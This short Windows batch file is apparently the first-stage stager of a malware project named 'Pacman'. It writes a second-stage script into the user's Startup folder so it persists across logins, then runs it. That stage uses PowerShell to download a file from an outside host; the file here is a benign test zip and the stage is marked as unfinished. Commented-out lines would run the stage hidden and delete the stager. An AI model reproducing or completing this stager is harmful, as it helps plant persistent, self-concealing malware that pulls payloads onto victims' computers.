@echo off
@REM inutal stager for Pacman
@REM created by: LAG

@REM variables
set "INITIALPATH=%cd%"
set "STARTUP=C:\Users\%username%\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup"
@REM move into startup directoty
cd "%STARTUP%"

@REM TODO: build out stage two
@REM write payloads to startup
(
    echo powershell -c "Invoke-WebRequest -Uri 'http://ipv4.download.thinkbroadband.com/10MB.zip' -OutFile 'poc.zip'"
) > stage2.cmd
@REM run payload
start stage2.cmd
@REM powershell Start-Process cmd.exe -windowstyle hidden "%STARTUP%\stage2.cmd"

@REM cd back into intal Location
cd "%INITIALPATH%"
@REM del inital.cmd

